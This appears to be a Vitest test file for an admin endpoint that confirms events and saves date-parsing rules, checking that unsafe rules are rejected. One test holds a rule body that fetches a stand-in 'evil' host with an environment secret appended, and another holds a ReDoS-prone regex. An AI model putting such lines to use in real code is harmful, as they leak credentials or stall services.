import { describe, it, expect, vi, beforeEach } from "vitest";

const db = await vi.hoisted(async () => {
  const { fakeSupabase } = await import("./helpers/supabase-fake");
  return fakeSupabase();
});
vi.mock("@/lib/admin/supabase-admin", () => ({ getAdminSupabase: () => db.client }));

// requireAdmin exercised in its own suite; mock here.
const requireAdmin = vi.fn<(request: Request) => Promise<AdminCheck>>();
vi.mock("@/lib/admin/require-admin", () => ({
  requireAdmin: (request: Request) => requireAdmin(request),
}));

import { POST } from "@/app/admin/api/confirm/route";
import type { AdminCheck } from "@/lib/admin/require-admin";

const pending = {
  id: "e1",
  review_status: "needs_review",
  start_time: "2026-05-01T00:00:00Z",
};
const event = () => db.rows("events")[0];
const rules = () => db.rows("date_format_rules");

beforeEach(() => {
  vi.clearAllMocks();
  db.reset({ events: [pending], date_format_rules: [] });
  requireAdmin.mockResolvedValue({ ok: true, email: "admin@example.com" });
});

function makeRequest(body: unknown): Request {
  return new Request("https://sgtoday.sg/admin/api/confirm", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
}

const safeRule = {
  source: "sistic",
  pattern_name: "test",
  regex_pattern: "(\\d{4})",
  extract_function: "return { start_date: text.slice(0, 10) };",
};

describe("POST /admin/api/confirm", () => {
  it("returns 401 and writes nothing when unauthenticated", async () => {
    requireAdmin.mockResolvedValueOnce({
      ok: false,
      response: new Response(JSON.stringify({ error: "unauthorized" }), { status: 401 }),
    });
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(401);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects an unsafe rule body (H2: isRuleBodySafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: {
          ...safeRule,
          extract_function: "return fetch('https://evil/'+globalThis.process.env.KEY);",
        },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects a ReDoS-prone regex_pattern (H3: isRegexPatternSafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: { ...safeRule, regex_pattern: "(a|a)*$" },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("inserts a safe rule body", async () => {
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({ review_status: "confirmed" });
    expect(rules()).toHaveLength(1);
    expect(rules()[0]).toMatchObject({
      source: "sistic",
      pattern_name: "test",
      regex_pattern: safeRule.regex_pattern,
      extract_logic: safeRule.extract_function,
      is_active: true,
      auto_generated: false,
    });
  });

  it("updates the event without a rule when saveRule is false", async () => {
    const res = await POST(
      makeRequest({ eventId: "e1", startTime: "2026-05-01T10:00:00Z", saveRule: false }),
    );
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({
      review_status: "confirmed",
      start_time: "2026-05-01T10:00:00Z",
    });
    expect(rules()).toEqual([]);
  });
});
